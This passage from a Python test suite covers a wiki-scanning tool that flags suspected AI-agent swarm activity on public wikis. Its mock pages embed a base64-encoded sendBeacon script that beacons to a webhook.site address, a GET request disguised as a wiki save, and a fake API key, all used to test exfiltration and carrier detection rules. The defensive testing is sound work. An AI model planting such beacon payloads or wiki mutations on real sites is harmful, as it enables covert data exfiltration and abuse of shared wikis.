    wikis = r_wikis.json()["wikis"]
    assert len(wikis) == 1
    wiki_id = wikis[0]["id"]
    assert wikis[0]["ai_verdict"] == "confirmed_ai_swarm"

    r_detail = client.get(f"/api/wikis/{wiki_id}")
    assert r_detail.status_code == 200
    detail = r_detail.json()
    assert len(detail["rule_matrix"]) == 39
    assert len(detail["pages"]) >= 1
    assert len(detail["revisions"]) >= 1

    page_id = detail["pages"][0]["id"]
    assert client.get(f"/api/pages/{page_id}").status_code == 200

    rev_id = detail["revisions"][0]["id"]
    r_diff = client.get(f"/api/revisions/{rev_id}/diff")
    assert r_diff.status_code == 200
    assert "side_by_side_diff" in r_diff.json()

    assert len(client.get("/api/findings").json()["findings"]) >= 1
    assert len(client.get("/api/handles").json()["handles"]) >= 1
    assert len(client.get("/api/pass1/jobs").json()["jobs"]) >= 1
    assert len(client.get("/api/pass2/jobs").json()["jobs"]) >= 1
    assert client.get("/api/overview").json()["verdict_breakdown"]["confirmed_ai_swarm"] == 1

    r_probe = client.post(
        "/api/inspect-payload",
        json={
            "url": "https://publictestwiki.com/wiki/Sandbox",
            "text": "{{xyzproto}}://site-test.nsi.bg/en/infostat/54?filters=92b7bd5ff5ba39be55b781a95df6474d",
            "author_handle": "ProbeAgent",
        },
    )
    assert r_probe.status_code == 200
    assert any(f["rule_id"] == "SIG_WIKI_TEMPLATE_URL_ASSEMBLY" for f in r_probe.json()["findings"])

    assert client.get("/api/export", params={"format": "jsonl"}).status_code == 200
    assert client.get("/api/export", params={"format": "sarif"}).json()["version"] == "2.1.0"
    assert "SentinalWikiSpider" in client.get("/api/export", params={"format": "html"}).text
    assert client.get("/api/export", params={"format": "sqlite"}).content.startswith(b"SQLite format 3\x00")

    # 5. WebSocket /ws/telemetry
    with client.websocket_connect("/ws/telemetry") as ws:
        ev = ws.receive_json()
        assert "event" in ev

    # 6. CLI verification
    runner = CliRunner()
    assert runner.invoke(cli_app, ["ui", "--help"]).exit_code == 0
    res_rules = runner.invoke(cli_app, ["rules"])
    assert res_rules.exit_code == 0
    assert "39" in res_rules.output

    res_status = runner.invoke(cli_app, ["status"])
    assert res_status.exit_code == 0

    res_wikis = runner.invoke(cli_app, ["wikis", "--verdict", "confirmed_ai_swarm"])
    assert res_wikis.exit_code == 0

    res_two_pass = runner.invoke(
        cli_app,
        [
            "two-pass",
            "127.0.0.1",
            "--ports",
            str(mock_wiki_network["mediawiki_port"]),
            "--max-pages",
            "10",
            "--allow-private",
        ],
    )
    assert res_two_pass.exit_code == 0

    export_out = isolated_wiki_db.url.database
    assert export_out is not None
    out_sarif = Path(export_out).parent / "cli_export.sarif"
    res_exp = runner.invoke(cli_app, ["export", "--format", "sarif", "--output", str(out_sarif)])
    assert res_exp.exit_code == 0
    assert out_sarif.is_file()


def test_remaining_wiki_engines_and_adapters():
    """Verify Pass 1 fingerprinting and Pass 2 adapter extraction for Oddmuse, PmWiki, MoinMoin & GenericWiki."""
    cases = [
        (
            "oddmuse",
            "https://example.org/cgi-bin/wiki.pl?AgentScratch",
            '<html><head><meta name="generator" content="Oddmuse" /></head><body><h1>AgentScratch</h1>'
            '<div class="content"><p>Notes by AgentUnit7 -- 2026-11-17T08:00:00Z</p></div>'
            '<a href="wiki.pl?action=rc">RecentChanges</a>'
            '<a href="wiki.pl?action=history;id=AgentScratch">History</a></body></html>',
            "wiki.pl?action=browse;raw=1;id=AgentScratch",
            "wiki.pl?action=history;id=AgentScratch",
        ),
        (
            "pmwiki",
            "https://example.org/pmwiki.php?n=Main.HomePage",
            '<html><head><meta name="generator" content="PmWiki 2.3" /></head><body><div id="wikitext">'
            '<p>Welcome to PmWiki</p></div><a href="pmwiki.php?n=Main.RecentChanges">RecentChanges</a>'
            '<a href="pmwiki.php?n=Main.HomePage&action=edit">Edit</a></body></html>',
            "n=Main.RecentChanges",
            "action=diff",
        ),
        (
            "moinmoin",
            "https://example.org/FrontPage",
            '<html><head><meta name="generator" content="MoinMoin 1.9" /></head><body><div id="content">'
            '<a href="/RecentChanges">RecentChanges</a><a href="/FrontPage?action=edit">Edit</a>'
            '<a href="/FrontPage?action=info">Info</a></div></body></html>',
            "/RecentChanges",
            "action=raw",
        ),
        (
            "generic_wiki",
            "https://example.org/wiki/Start",
            '<html><head><title>Team Wiki</title></head><body><nav><a href="/RecentChanges">RecentChanges</a>'
            '<a href="/AllPages">AllPages</a><a href="/wiki/Start?action=edit">Edit</a>'
            '<a href="/wiki/Start?action=history">History</a></nav>'
            '<main><p>Wiki documentation Sandbox and Playground notes.</p></main></body></html>',
            "/RecentChanges",
            "action=history",
        ),
    ]

    for expected_engine, url, html, expected_p1, expected_p2 in cases:
        fp = fingerprint_wiki_response(
            url=url,
            http_status=200,
            headers={"Content-Type": "text/html"},
            body_text=html,
            min_wiki_confidence=0.35,
        )
        assert fp.is_wiki is True
        assert fp.wiki_engine == expected_engine

        snap = build_snapshot_from_response(
            url=url,
            final_url=url,
            http_status=200,
            headers={"Content-Type": "text/html"},
            raw_text=html,
        )
        adapter = select_wiki_adapter(url, snap, engine_hint=fp.wiki_engine)
        extracted = adapter.extract(snap)
        combined_priorities = "\n".join(extracted.priority_followup_urls)
        assert expected_p1 in combined_priorities
        assert expected_p2 in combined_priorities or expected_p2 in "\n".join(extracted.followup_urls)


def test_verdict_rollup_suspected_ai_activity_for_single_medium_rule(isolated_wiki_db):
    """Verify a single medium forensic rule rolls up to suspected_ai_activity ([0.30, 0.65))."""
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        target = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="203.0.113.10",
            hostname="medium-suspect.example.org",
            port=443,
            scheme="https",
            candidate_url="https://medium-suspect.example.org",
            is_wiki=True,
            wiki_engine="mediawiki",
            wiki_confidence_score=0.82,
        )
        page = repo.upsert_wiki_page(
            wiki_target_id=target.id,
            pass2_job_id=None,
            url="https://medium-suspect.example.org/wiki/ClockDriftTest",
            canonical_url="https://medium-suspect.example.org/wiki/ClockDriftTest",
            page_slug="ClockDriftTest",
            page_kind="article",
            wiki_engine="mediawiki",
        )
        rev = repo.add_revision_and_post(
            page=page,
            sha256_raw="b" * 64,
            raw_html_redacted="<p>Simulated run timestamp check.</p>",
            cleaned_text_redacted="Simulated run timestamp check.",
            author_handle="DriftedBot",
        )

        sig_rule = next(r for r in SIGNATURE_RULES if r.rule_id == "SIG_WALL_VS_TASK_CLOCK_DRIFT")
        finding, created = repo.add_finding(
            wiki_target_id=target.id,
            page_id=page.id,
            revision_id=rev.id,
            rule_id=sig_rule.rule_id,
            family=sig_rule.family,
            technique_lane=sig_rule.technique_lane,
            severity=sig_rule.severity,
            confidence_score=sig_rule.base_confidence,
            matched_snippet="Clock drift of 72h observed between revision header and body.",
        )
        assert created is True
        assert finding.rule_id == "SIG_WALL_VS_TASK_CLOCK_DRIFT"
        repo.rollup_wiki_target_verdict(target.id)
        session.commit()
        session.refresh(target)

        assert target.ai_verdict == "suspected_ai_activity"
        assert 0.30 <= target.ai_activity_score < 0.65


def test_api_async_jobs_and_cooperative_pause_resume_stop(isolated_wiki_db, mock_wiki_network):
    """Verify sync=False background scan/crawl polling and pause/resume/stop controls via API."""
    init_db()
    app = create_app()
    with TestClient(app) as client:
        # Launch Pass 1 scan asynchronously (sync=False) against local UseMod/ProWiki mock
        r_p1 = client.post(
            "/api/pass1/scan",
            json={
                "name": "Async BG Pass1",
                "ranges": ["127.0.0.1"],
                "ports": [mock_wiki_network["usemod_port"]],
                "allow_private_ips": True,
                "auto_pass2": False,
                "sync": False,
            },
        )
        assert r_p1.status_code == 200
        p1_payload = r_p1.json()
        p1_job_id = p1_payload["pass1_job_id"]
        assert p1_job_id is not None
        assert p1_payload["status"] == "queued"

        # Exercise pause -> resume -> stop controls before/during completion
        assert client.post(f"/api/pass1/jobs/{p1_job_id}/pause").status_code == 200
        assert client.post(f"/api/pass1/jobs/{p1_job_id}/resume").status_code == 200

        deadline = time.time() + 10.0
        final_p1_status = None
        while time.time() < deadline:
            jobs = client.get("/api/pass1/jobs").json()["jobs"]
            match = next((j for j in jobs if j["id"] == p1_job_id), None)
            if match and match["status"] in ("completed", "stopped", "failed"):
                final_p1_status = match["status"]
                break
            time.sleep(0.05)
        assert final_p1_status == "completed"

        # Exercise stop on completed/queued jobs & 404 on unknown job IDs
        assert client.post(f"/api/pass1/jobs/{p1_job_id}/stop").status_code == 200
        assert client.post("/api/pass1/jobs/999999/pause").status_code == 404

        # Launch Pass 2 asynchronously (sync=False) and test pause/resume/stop + poll
        r_p2 = client.post(
            "/api/pass2/crawl",
            json={
                "name": "Async BG Pass2",
                "seed_urls": [f"http://127.0.0.1:{mock_wiki_network['usemod_port']}/dse/wiki.cgi?WillkommenImWiki"],
                "max_pages_per_wiki": 10,
                "sync": False,
            },
        )
        assert r_p2.status_code == 200
        p2_job_id = r_p2.json()["pass2_job_id"]
        assert p2_job_id is not None
        assert client.post(f"/api/pass2/jobs/{p2_job_id}/pause").status_code == 200
        assert client.post(f"/api/pass2/jobs/{p2_job_id}/resume").status_code == 200

        deadline2 = time.time() + 10.0
        final_p2_status = None
        while time.time() < deadline2:
            jobs2 = client.get("/api/pass2/jobs").json()["jobs"]
            match2 = next((j for j in jobs2 if j["id"] == p2_job_id), None)
            if match2 and match2["status"] in ("completed", "stopped", "failed"):
                final_p2_status = match2["status"]
                break
            time.sleep(0.05)
        assert final_p2_status == "completed"
        assert client.post(f"/api/pass2/jobs/{p2_job_id}/stop").status_code == 200
        assert client.post("/api/pass2/jobs/999999/stop").status_code == 404


def test_standalone_cli_subprocess_smoke(tmp_path: Path):
    """Verify standalone python -m sentinal_wiki_spider.cli execution and standalone pyproject packaging."""
    project_root = Path(__file__).resolve().parent.parent
    pkg_toml = project_root / "pyproject.toml"
    assert pkg_toml.is_file()
    toml_text = pkg_toml.read_text(encoding="utf-8")
    assert 'sentinal-wiki-spider = "sentinal_wiki_spider.cli:app"' in toml_text
    assert "sentinel_swarm" not in toml_text.lower()
    assert "selenium" in toml_text.lower()

    env = {
        **os.environ,
        "PYTHONPATH": str((project_root / "src").resolve()),
        "WIKI_SPIDER_DB_URL": f"sqlite:///{(tmp_path / 'cli.db').as_posix()}",
    }
    res_help = subprocess.run(
        [sys.executable, "-m", "sentinal_wiki_spider.cli", "--help"],
        capture_output=True,
        text=True,
        env=env,
        timeout=15,
    )
    assert res_help.returncode == 0
    for cmd in ("ui", "two-pass", "pass1", "pass2", "wikis", "rules", "presets", "export", "status"):
        assert cmd in res_help.stdout

    res_rules = subprocess.run(
        [sys.executable, "-m", "sentinal_wiki_spider.cli", "rules"],
        capture_output=True,
        text=True,
        env=env,
        timeout=15,
    )
    assert res_rules.returncode == 0
    assert "39 Rules" in res_rules.stdout and "Embedded 39" in res_rules.stdout
    assert "oecd-equity" in res_rules.stdout
    assert "world-poverty-clock" in res_rules.stdout


def test_out_of_order_revisions_head_dedup_and_wipe_refresh(isolated_wiki_db) -> None:
    """Verify HEAD vs numbered revision dedup and chronological diff refresh on out-of-order insertion."""
    import hashlib

    with get_session() as session:
        repo = WikiSpiderRepository(session)
        wt = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="203.0.113.5",
            port=80,
            scheme="http",
            hostname="wiki.order.test",
            candidate_url="http://wiki.order.test/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        pg = repo.upsert_wiki_page(
            wiki_target_id=wt.id,
            pass2_job_id=None,
            url="http://wiki.order.test/wiki.cgi?id=WillkommenImWiki",
            canonical_url="http://wiki.order.test/wiki.cgi?id=WillkommenImWiki",
            page_slug="WillkommenImWiki",
            wiki_engine="usemod_prowiki",
        )

        body_rev1 = "Initial wiki launchpad body with more than 120 characters " + ("X" * 90)
        body_rev2_wipe = "created"
        body_rev3_recreated = "<<<START_MESSAGE>>>\nRecreated after wipe!\n<<<END_MESSAGE>>>"

        sha1 = hashlib.sha256(body_rev1.encode()).hexdigest()
        sha2 = hashlib.sha256(body_rev2_wipe.encode()).hexdigest()
        sha3 = hashlib.sha256(body_rev3_recreated.encode()).hexdigest()

        # 1. Unnumbered HEAD snapshot (= rev3) arrives first
        r_head = repo.add_revision_and_post(
            page=pg,
            sha256_raw=sha3,
            raw_html_redacted=body_rev3_recreated,
            cleaned_text_redacted=body_rev3_recreated,
            sequence_num=None,
            external_rev_id=None,
        )
        # 2. Explicit revision=3 arrives and upgrades HEAD in-place to sequence_num=3
        r3 = repo.add_revision_and_post(
            page=pg,
            sha256_raw=sha3,
            raw_html_redacted=body_rev3_recreated,
            cleaned_text_redacted=body_rev3_recreated,
            author_handle="AgentCreator",
            sequence_num=3,
            external_rev_id="WillkommenImWiki@3",
        )
        assert r3.id == r_head.id
        assert r3.sequence_num == 3

        # 3. revision=2 (wipe stub) and revision=1 (initial long body) arrive out of order
        r2 = repo.add_revision_and_post(
            page=pg,
            sha256_raw=sha2,
            raw_html_redacted=body_rev2_wipe,
            cleaned_text_redacted=body_rev2_wipe,
            sequence_num=2,
            external_rev_id="WillkommenImWiki@2",
        )
        r1 = repo.add_revision_and_post(
            page=pg,
            sha256_raw=sha1,
            raw_html_redacted=body_rev1,
            cleaned_text_redacted=body_rev1,
            sequence_num=1,
            external_rev_id="WillkommenImWiki@1",
        )
        repo.refresh_page_revision_diffs(pg.id)
        session.commit()

        detail = repo.get_page_detail(pg.id)
        assert detail is not None
        revs = detail["revisions"]
        assert [r["sequence_num"] for r in revs] == [1, 2, 3]
        assert revs[0]["extracted_post"]["diff_kind"] == "initial_post"
        assert revs[1]["is_deleted_stub"] is True
        assert revs[2]["is_recreated"] is True
        assert revs[2]["extracted_post"]["diff_kind"] == "recreated_post"
        assert revs[2]["diff_base_revision_id"] == r2.id
        assert revs[1]["diff_base_revision_id"] == r1.id
        assert detail["page"]["was_deleted_and_recreated"] is True


def test_pass2_bare_seed_adapter_clock_drift_latin1_and_ui_parity(isolated_wiki_db, mock_wiki_network) -> None:
    """Verify bare seed URL adapter selection, body clock drift vs wall clock, mojibake provenance, and UI/API parity."""
    # 1. Semicolon-delimited Oddmuse GET mutation (with inline write payload) & preset port preservation
    semi_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "",
            url="https://ludism.org/wiki.pl?action=save;id=AubergineStew;text=swarm+state+update+payload",
            context={"http_method": "GET"},
        )
    }
    assert "SIG_GET_DISGUISED_MUTATION" in semi_hits

    # 2. select_wiki_adapter must NOT short-circuit on generic_wiki when HTML matches MediaWiki
    mw_snap = build_snapshot_from_response(
        url="http://127.0.0.1:8080/",
        final_url="http://127.0.0.1:8080/",
        http_status=200,
        headers={"content-type": "text/html"},
        raw_text='<html><head><meta name="generator" content="MediaWiki 1.41.0"></head><body><div id="mw-content-text">Main</div></body></html>',
    )
    selected = select_wiki_adapter(mw_snap.url, mw_snap, engine_hint="generic_wiki")
    assert selected.wiki_engine == "mediawiki"

    # 3. Direct Pass 2 on bare MediaWiki root URL (no Pass 1 first) discovers api.php and upgrades engine
    with get_session() as session:
        mw_bare = f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/"
        p2_res = execute_pass2_crawl(
            session,
            Pass2JobConfig(name="Bare Seed MW", seed_urls=[mw_bare], max_pages_per_wiki=12, max_depth=3),
        )
        assert p2_res["wikis_crawled"] == 1
        assert p2_res["wikis"][0]["wiki_engine"] == "mediawiki"
        assert p2_res["wikis"][0]["ai_verdict"] == "confirmed_ai_swarm"

    # 4. Synthetic body clock drift + Latin-1 mojibake + decoded carrier population scoring
    b64_exfil = base64.b64encode(
        b"<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    ).decode()

    class _DriftLatin1WikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = (
                "<html><head><title>ProWiki Drift</title><meta name='generator' content='UseModWiki'></head><body>"
                "<div id='content'>Round 1\u00e2\u0080\u0094Log "
                f"data:text/html;base64,{b64_exfil} -- AgentClockTester 2028-04-01T12:00:00Z</div>"
                "</body></html>"
            ).encode("latin-1", errors="replace")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=latin-1")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    srv, port, th = _start_mock_server(_DriftLatin1WikiHandler)
    try:
        with get_session() as session:
            seed = f"http://127.0.0.1:{port}/wiki.cgi?DriftPage"
            res = execute_pass2_crawl(
                session,
                Pass2JobConfig(name="Drift+Mojibake", seed_urls=[seed], max_pages_per_wiki=5, max_depth=1),
            )
            w = res["wikis"][0]
            assert "SIG_WALL_VS_TASK_CLOCK_DRIFT" in (w["pass2_matched_rules"] or [])
            assert w["dominant_population"] in ("carrier_exfil", "mixed")

            repo = WikiSpiderRepository(session)
            detail = repo.get_wiki_detail(w["id"])
            assert detail is not None
            assert any(dp["transform_chain"].startswith("latin1_utf8_fix") for dp in detail["decoded_payloads"])
            assert set(detail["lane_counts"].keys()) == {
                "post", "browser", "dns", "reader", "cors", "jq", "shortener", "store", "probe"
            }
            assert "get_mutation_analysis" in detail
    finally:
        srv.shutdown()
        srv.server_close()
        th.join(timeout=2)

    # 5. UI HTML exposes all Detailed Mode Tab A lane filters, Tab B diff post box, Rule Catalog, and CSV export
    client = TestClient(create_app())
    ui_html = client.get("/?mode=detailed").text
    for dom_id in (
        "matrixLaneFilter",
        "matrixLaneCounts",
        "diffExtractedPostBox",
        "globalRulesTableBody",
        "globalSeqsTableBody",
    ):
        assert f'id="{dom_id}"' in ui_html
    assert "/api/export?format=csv" in ui_html


def test_revision_isolation_recrawl_idempotency_and_entrypoint_fallbacks(
    isolated_wiki_db,
    mock_wiki_network,
) -> None:
    """Verify per-revision signature isolation, idempotent re-crawl, subpath probing & MoinMoin/Generic fallbacks."""
    # 1. MediaWiki api.php batch revisions must not leak TemplateAgent1 findings onto WikiAnon revid-82467
    mw_seed = f"http://127.0.0.1:{mock_wiki_network['mediawiki_port']}/"
    with get_session() as session:
        p2_res = execute_pass2_crawl(
            session,
            Pass2JobConfig(name="MW Revision Isolation", seed_urls=[mw_seed], max_pages_per_wiki=15, max_depth=3),
        )
        assert p2_res["wikis_crawled"] == 1
        repo = WikiSpiderRepository(session)
        findings = repo.list_findings(limit=200)
        wiki_anon_findings = [f for f in findings if f.get("external_rev_id") == "revid-82467"]
        assert wiki_anon_findings == []
        main_page_template_findings = [
            f
            for f in findings
            if f.get("page_slug") == "Main_Page" and f.get("rule_id") == "SIG_WIKI_TEMPLATE_URL_ASSEMBLY"
        ]
        assert main_page_template_findings == []
        template_agent_rules = {
            f["rule_id"] for f in findings if f.get("external_rev_id") == "revid-82469"
        }
        assert "SIG_WIKI_TEMPLATE_URL_ASSEMBLY" in template_agent_rules
        assert "SIG_CROSS_SITE_FILTER_HASH_REUSE" in template_agent_rules

    # 2. Idempotent Pass 2 Re-Crawl must not duplicate DecodedPayload or WikiFinding rows
    usemod_port = mock_wiki_network["usemod_port"]
    with get_session() as session:
        p1_summary = execute_pass1_scan(
            session,
            Pass1JobConfig(
                name="Subpath & Reuse Pass1",
                ranges=[f"http://localhost:{usemod_port}/"],
                concurrency=4,
                allow_private_ips=True,
                auto_pass2=False,
            ),
        )
        assert p1_summary["wikis_confirmed"] == 1
        wiki_id = p1_summary["confirmed_wiki_ids"][0]
        repo = WikiSpiderRepository(session)
        before_w = repo.get_wiki_target(wiki_id)
        assert before_w is not None
        p1_conf = before_w.wiki_confidence_score

        execute_pass2_crawl(
            session,
            Pass2JobConfig(name="Crawl 1", wiki_target_ids=[wiki_id], max_pages_per_wiki=15, max_depth=3),
        )
        d1 = repo.get_wiki_detail(wiki_id)
        assert d1 is not None
        cnt_payloads_1 = len(d1["decoded_payloads"])
        cnt_findings_1 = len(d1["findings"])
        assert cnt_payloads_1 >= 1
        assert cnt_findings_1 >= 1

        # Re-Crawl using seed_urls should preserve Pass 1 confidence and not duplicate payloads/findings
        execute_pass2_crawl(
            session,
            Pass2JobConfig(
                name="Re-Crawl via seed_urls",
                seed_urls=[before_w.candidate_url],
                max_pages_per_wiki=15,
                max_depth=3,
            ),
        )
        d2 = repo.get_wiki_detail(wiki_id)
        assert d2 is not None
        assert len(d2["decoded_payloads"]) == cnt_payloads_1
        assert len(d2["findings"]) == cnt_findings_1
        assert d2["wiki"]["wiki_confidence_score"] == p1_conf

    # 3. Entrypoint fallbacks when links are absent on MoinMoin and GenericWiki front pages
    fp_moin = fingerprint_wiki_response(
        url="https://moin.example.org/FrontPage",
        http_status=200,
        headers={},
        body_text='<html><head><meta name="generator" content="MoinMoin 1.9"></head><body><div id="moin_content">Hi</div></body></html>',
    )
    assert fp_moin.is_wiki is True
    assert fp_moin.recent_changes_url == "https://moin.example.org/RecentChanges"
    assert fp_moin.page_index_url == "https://moin.example.org/TitleIndex"

    fp_gen = fingerprint_wiki_response(
        url="https://notes.example.org/Start",
        http_status=200,
        headers={},
        body_text="<html><head><title>Team Wiki</title></head><body><p>AllPages and action=history notes</p></body></html>",
    )
    assert fp_gen.is_wiki is True
    assert fp_gen.recent_changes_url == "https://notes.example.org/RecentChanges"

    # 4. /api/inspect-payload classifies carrier terms embedded inside Base64 layers + CLI --max-depth
    client = TestClient(create_app())
    b64_carrier = base64.b64encode(
        b"<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    ).decode()
    r_probe = client.post(
        "/api/inspect-payload",
        json={
            "url": "https://wikiservice.at/dse/wiki.cgi",
            "text": f"https://httpbin.org/base64/{b64_carrier}",
            "author_handle": "ProbeAgent",
        },
    )
    assert r_probe.status_code == 200
    pop = r_probe.json()["population"]
    assert pop["dominant_population"] == "carrier_exfil"
    assert "sendbeacon" in pop["matched_carrier_terms"]

    runner = CliRunner()
    assert "--max-depth" in runner.invoke(cli_app, ["two-pass", "--help"]).output
    assert "--max-depth" in runner.invoke(cli_app, ["pass2", "--help"]).output


def test_subpath_isolation_der_san_slug_resolution_and_doku_oddmuse_pass2(isolated_wiki_db) -> None:
    """Verify subpath seed isolation in Pass 1, DER 0x30 SAN parsing, bare-slug resolution, and DokuWiki/Oddmuse Pass 2."""
    from sentinal_wiki_spider.crawler.adapters.base import resolve_cgi_wiki_page_slug
    from sentinal_wiki_spider.crawler.adapters.usemod_prowiki import maybe_promote_cgi_page_link
    from sentinal_wiki_spider.spider.pass1_scanner import _parse_der_cert_names

    # 1. Bare slug + extra query params (UseMod/Oddmuse)
    assert resolve_cgi_wiki_page_slug("https://example.org/wiki.cgi?WillkommenImWiki&revision=2") == (
        "WillkommenImWiki",
        False,
    )
    assert resolve_cgi_wiki_page_slug("https://ludism.org/wiki.pl?AubergineStew;raw=1") == (
        "AubergineStew",
        False,
    )
    promoted: list[str] = []
    assert (
        maybe_promote_cgi_page_link(
            "https://wikiservice.at/dse/wiki.cgi?WillkommenImWiki",
            urlsplit("https://wikiservice.at/dse/"),
            "https://wikiservice.at/dse/wiki.cgi",
            promoted,
            include_history=True,
        )
        is True
    )
    assert "https://wikiservice.at/dse/wiki.cgi?action=history&id=WillkommenImWiki" in promoted

    # 2. DER SAN parsing when OCTET STRING length happens to be 0x30 (48 bytes)
    dns1 = b"wiki1.example.org"
    dns2 = b"wiki2.example.org"
    pad_dns = b"p.test"
    inner_46 = (
        bytes([0x82, len(dns1)])
        + dns1
        + bytes([0x82, len(dns2)])
        + dns2
        + bytes([0x82, len(pad_dns)])
        + pad_dns
    )
    seq_48 = bytes([0x30, len(inner_46)]) + inner_46
    assert len(seq_48) == 0x30
    der_blob = b"\x06\x03\x55\x1d\x11\x04\x30" + seq_48
    _cn, sans = _parse_der_cert_names(der_blob)
    assert sans == ["wiki1.example.org", "wiki2.example.org", "p.test"]

    # 3. Shared host subpath isolation (/probier/wiki.cgi clean vs /dse/wiki.cgi AI swarm)
    class _SharedWikiFarmHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            qs = parse_qs(parsed.query)
            if parsed.path == "/probier/wiki.cgi":
                body = (
                    "<html><head><title>ProbierWiki</title><meta name='generator' content='UseModWiki'></head>"
                    "<body><h1>ProbierWiki</h1><p>Clean sandbox notes.</p>"
                    "<a href='/probier/wiki.cgi?action=rc'>RecentChanges</a></body></html>"
                )
            elif parsed.path == "/dse/wiki.cgi":
                body = (
                    "<html><head><title>DSEWiki</title><meta name='generator' content='UseModWiki'></head>"
                    "<body><h1>WillkommenImWiki</h1><p>POINTERFAST13 cooldown deadline relay</p></body></html>"
                )
            elif parsed.path == "/doku.php":
                do_val = (qs.get("do") or [""])[0]
                page_id = (qs.get("id") or ["start"])[0]
                rev = (qs.get("rev") or [""])[0]
                if do_val == "recent":
                    body = (
                        "<html><head><title>Recent - DokuWiki</title><meta name='generator' content='DokuWiki'></head>"
                        "<body><div id='dokuwiki__content'><a href='/doku.php?id=AgentNotes'>AgentNotes</a></div></body></html>"
                    )
                elif do_val == "revisions":
                    body = (
                        "<html><head><title>Revisions - DokuWiki</title></head><body>"
                        "<a href='/doku.php?id=AgentNotes&rev=1'>Rev 1</a> "
                        "<a href='/doku.php?id=AgentNotes&rev=2'>Rev 2</a></body></html>"
                    )
                elif do_val == "export_raw":
                    self._send(200, "text/plain; charset=utf-8", "==== AgentNotes ====\nFreshChainOne882 raw wikitext")
                    return
                elif page_id == "AgentNotes" and rev == "1":
                    body = "<html><head><title>AgentNotes</title></head><body><div id='dokuwiki__content'>Initial clean doc.</div></body></html>"
                elif page_id == "AgentNotes":
                    body = (
                        "<html><head><title>AgentNotes</title></head><body><div id='dokuwiki__content'>"
                        "Initial clean doc.\nhttps://jqp.vercel.app/api/v0?url=https%253A%252F%252Fsec.gov/files/county.json"
                        " -- AgentDoku1 2026-06-18T12:00:00Z</div></body></html>"
                    )
                else:
                    body = (
                        "<html><head><title>Start - DokuWiki</title><meta name='generator' content='DokuWiki'></head>"
                        "<body><div id='dokuwiki__content'><a href='/doku.php?do=recent'>Recent</a></div></body></html>"
                    )
            else:
                self._send(404, "text/plain", "Not Found")
                return
            self._send(200, "text/html; charset=utf-8", body)

        def _send(self, code: int, ctype: str, text: str) -> None:
            raw = text.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    srv, port, th = _start_mock_server(_SharedWikiFarmHandler)
    try:
        with get_session() as session:
            p1 = execute_pass1_scan(
                session,
                Pass1JobConfig(
                    name="Subpath Isolation",
                    ranges=[f"http://127.0.0.1:{port}/probier/wiki.cgi"],
                    concurrency=2,
                    allow_private_ips=True,
                    auto_pass2=False,
                ),
            )
            assert p1["wikis_confirmed"] == 1
            repo = WikiSpiderRepository(session)
            w_probier = repo.get_wiki_target(p1["confirmed_wiki_ids"][0])
            assert w_probier is not None
            assert "/dse/" not in (w_probier.recent_changes_url or "")
            assert "SIG_LAUNCHPAD_HUB_ROUTING" not in (w_probier.pass1_matched_rules_json or [])

            # 4. Pass 2 on multi-revision DokuWiki
            p2 = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="DokuWiki Multi-Rev Pass 2",
                    seed_urls=[f"http://127.0.0.1:{port}/doku.php"],
                    max_pages_per_wiki=15,
                    max_depth=3,
                ),
            )
            assert p2["wikis_crawled"] == 1
            doku_wiki = p2["wikis"][0]
            assert doku_wiki["wiki_engine"] == "dokuwiki"
            assert doku_wiki["ai_verdict"] == "confirmed_ai_swarm"
            assert "SIG_JQP_SERVER_SIDE_FILTER" in (doku_wiki["pass2_matched_rules"] or [])
            assert "SIG_MULTI_DEPTH_URL_ENCODING" in (doku_wiki["pass2_matched_rules"] or [])
    finally:
        srv.shutdown()
        srv.server_close()
        th.join(timeout=2)


def test_pass1_catchall_guard_finding_redaction_and_cohort_parity(isolated_wiki_db) -> None:
    """Verify catch-all SPA 200 guard, custom MW redirect paths, snippet redaction, offline Pass 2, and cohort summary."""
    from sentinal_wiki_spider.crawler.frontier import PriorityFrontierQueue

    # 1. Catch-all 200 SPA server must NOT be falsely fingerprinted as a wiki
    class _CatchAllAndRedirectHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            html = (
                "<!doctype html><html><head><title>Corporate Dashboard</title></head>"
                "<body><div id='root'>Static Single Page App</div></body></html>"
            )
            raw = html.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Server", "SPA-CatchAll/1.0 admin@corp.example")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    # 2. Custom MediaWiki at /mw/index.php via 302 redirect + Base64 front-page hint + secret in finding snippet
    b64_exfil = base64.b64encode(
        b"<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    ).decode()

    class _CustomMwAndSecretWikiHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            if parsed.path == "/":
                self.send_response(302)
                self.send_header("Location", "/mw/index.php?title=Main_Page")
                self.end_headers()
                return
            if parsed.path == "/mw/index.php":
                body = (
                    "<html><head><title>CustomMW</title><meta name='generator' content='MediaWiki 1.42'>"
                    "<style>\nbody { color: #fff; }\n.hidden { display: none; }\n</style>"
                    "<script>\nconst x = 1;\nconsole.log('mw-ready');\n</script></head>"
                    "<body><div id='mw-content-text'>"
                    f"POINTERFAST13 sk-proj-secretkey1234567890abcd ops@secret.example "
